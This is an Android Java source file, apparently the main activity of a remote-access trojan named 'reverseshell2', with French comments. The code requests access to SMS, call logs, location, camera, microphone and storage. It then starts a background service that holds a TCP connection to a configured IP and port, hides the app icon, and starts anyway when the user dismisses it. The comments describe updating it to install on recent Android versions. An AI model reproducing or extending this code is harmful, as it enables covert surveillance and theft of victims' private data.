package com.example.reverseshell2;

import androidx.appcompat.app.AppCompatActivity;
import androidx.core.app.ActivityCompat;
import androidx.core.content.ContextCompat;

import android.Manifest;
import android.app.Activity;
import android.content.Context;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.os.Build;
import android.os.Bundle;
import android.os.PowerManager;
import android.util.Log;

import java.util.ArrayList;
import java.util.List;


public class MainActivity extends AppCompatActivity {

    Activity activity = this;
    Context context;
    static String TAG = "MainActivityClass";
    private PowerManager.WakeLock mWakeLock = null;

    private static final int REQ_PERMISSIONS = 101;
    private boolean started = false;

    // [FIX] targetSdk 24 (requis pour installer sur Android 14/15/16) : les
    // permissions dangereuses doivent etre accordees a l'execution. Elles sont
    // demandees une seule fois au premier lancement (dialogue systeme), puis
    // le service demarre comme avant.
    private static final String[] DANGEROUS_PERMISSIONS = {
            Manifest.permission.READ_SMS,
            Manifest.permission.READ_CALL_LOG,
            Manifest.permission.READ_PHONE_STATE,
            Manifest.permission.ACCESS_FINE_LOCATION,
            Manifest.permission.ACCESS_COARSE_LOCATION,
            Manifest.permission.CAMERA,
            Manifest.permission.RECORD_AUDIO,
            Manifest.permission.READ_EXTERNAL_STORAGE,
            Manifest.permission.WRITE_EXTERNAL_STORAGE,
    };

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        overridePendingTransition(0, 0);
        context = getApplicationContext();
        Log.d(TAG, config.IP + "\t" + config.port);

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            List<String> missing = new ArrayList<>();
            for (String perm : DANGEROUS_PERMISSIONS) {
                if (ContextCompat.checkSelfPermission(this, perm)
                        != PackageManager.PERMISSION_GRANTED) {
                    missing.add(perm);
                }
            }
            if (!missing.isEmpty()) {
                try {
                    ActivityCompat.requestPermissions(this,
                            missing.toArray(new String[0]), REQ_PERMISSIONS);
                    return;
                } catch (Throwable t) {
                    Log.e(TAG, "requestPermissions error", t);
                }
            }
        }
        startApp();
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions,
                                           int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        if (requestCode == REQ_PERMISSIONS) {
            startApp();
        }
    }

    /** Lance mainService (foreground) puis masque l'icone si configure. */
    private void startApp() {
        if (started) {
            return;
        }
        started = true;
        // Lancement du service qui maintient la connexion TCP en arriere-plan (headless).
        Intent serviceIntent = new Intent(context, mainService.class);
        try {
            ContextCompat.startForegroundService(context, serviceIntent);
        } catch (Throwable t) {
            Log.e(TAG, "startForegroundService error", t);
        }
        if (config.icon) {
            try {
                new functions(activity).hideAppIcon(context);
            } catch (Throwable t) {
                Log.e(TAG, "hideAppIcon error", t);
            }
        }
        finish();
        overridePendingTransition(0, 0);
    }

    @Override
    protected void onDestroy() {
        // Si l'activite est fermee sans reponse (bouton retour...), le service
        // demarre quand meme pour ne pas laisser l'app inactive.
        if (!started) {
            startApp();
        }
        super.onDestroy();
    }
}
